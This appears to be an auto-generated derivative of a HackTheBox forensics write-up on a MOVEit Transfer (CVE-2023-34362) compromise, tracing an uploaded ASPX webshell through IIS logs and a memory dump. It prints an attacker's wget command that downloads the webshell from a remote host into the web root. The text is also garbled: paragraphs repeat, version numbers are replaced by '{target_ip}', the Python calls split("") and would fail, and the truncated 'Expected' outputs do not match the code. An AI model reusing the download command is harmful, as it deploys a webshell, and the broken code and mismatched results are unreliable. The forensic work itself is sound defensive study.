# i-like-to

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D0E54B56D4E25691`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Sherlocks/i-like-to/index.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Sherlocks/i-like-to/index.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `memory_forensics`
**Platform:** CTF 11
**Difficulty:** 

## Description

攻击者上传的 ASPX webshell 的名称是什么？ 在 \Triage\uploads\auto\C%3A\inetpub\logs\LogFiles\W3SVC2\u_ex230712.log 中，对 HTTP 请求进行排查时，将所有请求的 User-Agent 提取出来 得到 在其中注意到 Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html) 和 Ruby 两个 User-Agent 值，很明显为 Nmap 和 Metasploit 的 User-Agent 结合 Nmap 和 Metasploit 两款工具的特征，可以定位这两个 User-Agent 就是攻击源。并且还存在一个可疑的 User-AgentCWinInetHTTPClient 将这三个 User-Agnet 的请求进行提取 得到 结合 CVE-2023-34362 漏洞的利用信息，可以发现攻击流量 ['/machine2.aspx', 'CWinInetHTTPClient'] 同时在后续的流量中，定位到以下记录 文件名很符合答案掩码，同时 aspx 符合 webshell 的部署常用格式，并且这个 filename 并非 MOVEit 服务的一部分 在 TimelineExplorer 中查找这个文件 move.aspx $ strings I-like-to-27a787c5.vmem | grep "move.aspx" http://{target_ip}:9001/move.aspx http://{target_ip}:9001/move.aspx [33mhttp://{target_ip}:9001/move.aspx wget http://{target_ip}:9001/move.aspx -OutFil c:\MOVEitTransfer\wwwroot\move.aspx c:\moveittransfer\wwwroot\move.aspx ......

## Concept

攻击者上传的 ASPX webshell 的名称是什么？ 在 \Triage\uploads\auto\C%3A\inetpub\logs\LogFiles\W3SVC2\u_ex230712.log 中，对 HTTP 请求进行排查时，将所有请求的 User-Agent 提取出来 得到 在其中注意到 Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html) 和 Ruby 两个 User-Agent 值，很明显为 Nmap 和 Metasploit 的 User-Agent 结合 Nmap 和 Metasploit 两款工具的特征，可以定位这两个 User-Agent 就是攻击源。并且还存在一个可疑的 User-AgentCWinInetHTTPClient 将这三个 User-Agnet 的请求进行提取 得到 结合 CVE-2023-34362 漏洞的利用信息，可以发现攻击流量 ['/machine2.aspx', 'CWinInetHTTPClient'] 同时在后续的流量中，定位到以下记录 文件名很符合答案掩码，同时 aspx 符合 webshell 的部署常用格式，并且这个 filename 并非 MOVEit 服务的一部分 在 TimelineExplorer 中查找这个文件 move.aspx $ strings I-like-to-27a787c5.vmem | grep "move.aspx" http://{target_ip}:9001/move.aspx http://{target_ip}:9001/move.aspx [33mhttp://{target_ip}:9001/move.aspx wget http://{target_ip}:9001/move.aspx -OutFil c:\MOVEitTransfer\wwwroot\move.aspx c:\moveittransfer\wwwroot\move.aspx ......

## Objective

Reproduce the documented solution for i-like-to and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 附件解压
- 附件解压 (command 2)
- MFT 数据解析
- Task 1

## Tools

nmap, wget, python, strings, file, volatility, git, sherlock

## Phases

### analysis: 附件解压

首先，先将附件解压后，得到 将 Triage.zip 解压后，得到目录树（经过 URL Decode） 很明显为 Windows 的日志文件

Documented artifact:
D:.
    I-like-to-27a787c5.vmem
    Triage.zip

### analysis: 附件解压 (command 2)

首先，先将附件解压后，得到 将 Triage.zip 解压后，得到目录树（经过 URL Decode） 很明显为 Windows 的日志文件

Documented artifact:
D:.
├─results
└─uploads
    ├─auto
    │  ├─\\.\C:
    │  │  └─Windows
    │  │      └─System32
    │  │          └─LogFiles
    │  │              └─WMI
    │  │                  └─RtBackup
    │  └─C:
    │      ├─$Recycle.Bin
    │      │  └─S-1-5-21-4088429403-1159899800-2753317549-500
    │      ├─inetpub
    │      │  └─logs
    │      │      ├─FailedReqLogFiles
    │      │      └─LogFiles
    │      │          └─W3SVC2
    │      ├─MOVEitTransfer
    │      │  └─Logs
    │      ├─ProgramData
    │      │  └─Microsoft
    │      │      ├─Windows
    │      │      │  └─Start Menu
    │      │      │      └─Programs
    │      │      └─Windows Defender
    │      │          └─Support
    │      ├─Users
    │      │  ├─.NET v4.5
    │      │  │  └─AppData
    │      │  │      ├─Local
    │      │  │      │  └─Microsoft
    │      │  │      │      └─Windows
    │      │  │      └─Roaming
    │      │  │          └─Microsoft
    │      │  │              └─Internet Explorer
    │      │  │                  └─Quick Launch
    │      │  ├─.NET v4.5 Classic
    │      │  │  └─AppData
    │      │  │      ├─Local
    │      │  │      │  └─Microsoft
    │      │  │      │      └─Windows

### analysis: MFT 数据解析

使用 MFTExplorer 读取 \iliketo\Triage\Triage\uploads\ntfs\%5C%5C.%5CC%3A\$MFT 文件 可以还原出来 NTFS 文件系统的结构数据 同时，使用 MFTECmd+TimelineExplorer 进行时间线分析 对得到的 20240322151222_MFTECmd_$MFT_Output.csv 文件，使用 TimelineExplorer 进行加载

```bash
PS D:\_Tools\_ForensicAnalyzer\MFTECmd> .\MFTECmd.exe -f D:\Downloads\iliketo\Triage\Triage\uploads\ntfs\%5C%5C.%5CC%3A\$MFT --csv D:\Downloads\iliketo\Triage\Triage\uploads\ntfs\
MFTECmd version {target_ip}

Author: Eric Zimmerman (saericzimmerman@gmail.com)
https://github.com/EricZimmerman/MFTECmd

Command line: -f D:\Downloads\iliketo\Triage\Triage\uploads\ntfs\%5C%5C.%5CC%3A\$MFT --csv ./out.csv

Warning: Administrator privileges not found!

File type: Mft

Processed D:\Downloads\iliketo\Triage\Triage\uploads\ntfs\%5C%5C.%5CC%3A\MFT in 4.5830 seconds

D:\Downloads\iliketo\Triage\Triage\uploads\ntfs\%5C%5C.%5CC%3A\$MFT: FILE records found: 318,161 (Free records: 214,500) File size: 520.2MB
Path to ./out.csv doesn't exist. Creating...
        CSV output will be saved to D:\Downloads\iliketo\Triage\Triage\uploads\ntfs\20240322151222_MFTECmd_$MFT_Output.csv
```

**Expected:** Output.

### analysis: Task 1

攻击者上传的 ASPX webshell 的名称是什么？ 在 \Triage\uploads\auto\C%3A\inetpub\logs\LogFiles\W3SVC2\u_ex230712.log 中，对 HTTP 请求进行排查时，将所有请求的 User-Agent 提取出来 得到 在其中注意到 Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html) 和 Ruby 两个 User-Agent 值，很明显为 Nmap 和 Metasploit 的 User-Agent 结合 Nmap 和 Metasploit 两款工具的特征，可以定位这两个 User-Agent 就是攻击源。并且还存在一个可疑的 User-AgentCWinInetHTTPClient 将这三个 User-Agnet 的请求进行提取 得到 结合 CVE-2023-34362 漏洞的利用信息，可以发现攻击流量 ['/machine2.aspx', 'CWinInetHTTPClient'] 同时在后续的流量中，定位到

```python
with open("./u_ex230712.log", "r") as f:
    logs = [i.split("") for i in f.read().split("\n") if i.startswith("2023-07-12")]
for i in logs:
    while "-" in i:
        i.remove("-")
user_agent = []

for i in logs:
    if i[7] in user_agent:
        continue
    else:
        user_agent.append(i[7])

print("\n".join(user_agent))
```

**Expected:** ['/', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/nmaplowercheck1689156596', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/robots.txt', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/evox/about', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/HNAP1', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/sdk', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/.git/HEAD', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/favicon.ico', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/', 'Ruby']
['/machine2.aspx', 'CWinInetHTTPClient']
['/guestaccess.aspx', 'Ruby']
['/api/v1/token', 'Ruby']
['/api/v1/folders', 'Ruby']
['/api/v1/files/974134622', 'Ruby']
['/api/v1/files/974134892', 'Ruby']
['/ap

### analysis: Task 1 (command 2)

攻击者上传的 ASPX webshell 的名称是什么？ 在 \Triage\uploads\auto\C%3A\inetpub\logs\LogFiles\W3SVC2\u_ex230712.log 中，对 HTTP 请求进行排查时，将所有请求的 User-Agent 提取出来 得到 在其中注意到 Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html) 和 Ruby 两个 User-Agent 值，很明显为 Nmap 和 Metasploit 的 User-Agent 结合 Nmap 和 Metasploit 两款工具的特征，可以定位这两个 User-Agent 就是攻击源。并且还存在一个可疑的 User-AgentCWinInetHTTPClient 将这三个 User-Agnet 的请求进行提取 得到 结合 CVE-2023-34362 漏洞的利用信息，可以发现攻击流量 ['/machine2.aspx', 'CWinInetHTTPClient'] 同时在后续的流量中，定位到

Documented artifact:
Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)
AnyConnect+Darwin_i386+3.1.05160
Mozilla/5.0+(X11;+Linux+x86_64;+rv:102.0)+Gecko/20100101+Firefox/102.0
Ruby
CWinInetHTTPClient
Mozilla/5.0+(Macintosh;+Intel+Mac+OS+X+10_15_7)+AppleWebKit/537.36+(KHTML,+like+Gecko)+Chrome/{target_ip}+Safari/537.36

**Expected:** ['/', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/nmaplowercheck1689156596', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/robots.txt', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/evox/about', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/HNAP1', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/sdk', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/.git/HEAD', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/favicon.ico', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/', 'Ruby']
['/machine2.aspx', 'CWinInetHTTPClient']
['/guestaccess.aspx', 'Ruby']
['/api/v1/token', 'Ruby']
['/api/v1/folders', 'Ruby']
['/api/v1/files/974134622', 'Ruby']
['/api/v1/files/974134892', 'Ruby']
['/ap

### analysis: Task 1 (command 3)

攻击者上传的 ASPX webshell 的名称是什么？ 在 \Triage\uploads\auto\C%3A\inetpub\logs\LogFiles\W3SVC2\u_ex230712.log 中，对 HTTP 请求进行排查时，将所有请求的 User-Agent 提取出来 得到 在其中注意到 Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html) 和 Ruby 两个 User-Agent 值，很明显为 Nmap 和 Metasploit 的 User-Agent 结合 Nmap 和 Metasploit 两款工具的特征，可以定位这两个 User-Agent 就是攻击源。并且还存在一个可疑的 User-AgentCWinInetHTTPClient 将这三个 User-Agnet 的请求进行提取 得到 结合 CVE-2023-34362 漏洞的利用信息，可以发现攻击流量 ['/machine2.aspx', 'CWinInetHTTPClient'] 同时在后续的流量中，定位到

```python
with open("./u_ex230712.log", "r") as f:
    logs = [i.split("") for i in f.read().split("\n") if i.startswith("2023-07-12")]
for i in logs:
    while "-" in i:
        i.remove("-")

user_agent = ["Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)", "Ruby", "CWinInetHTTPClient"]

res = []

for i in logs:
    if i[7] in user_agent:
        if [i[4], i[7]] in res:
            continue
        else:
            res.append([i[4], i[7]])
for i in res:
    print(i)
```

**Expected:** ['/', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/nmaplowercheck1689156596', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/robots.txt', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/evox/about', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/HNAP1', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/sdk', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/.git/HEAD', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/favicon.ico', 'Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)']
['/', 'Ruby']
['/machine2.aspx', 'CWinInetHTTPClient']
['/guestaccess.aspx', 'Ruby']
['/api/v1/token', 'Ruby']
['/api/v1/folders', 'Ruby']
['/api/v1/files/974134622', 'Ruby']
['/api/v1/files/974134892', 'Ruby']
['/ap

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Sherlocks/i-like-to/index.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Sherlocks/i-like-to/index.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
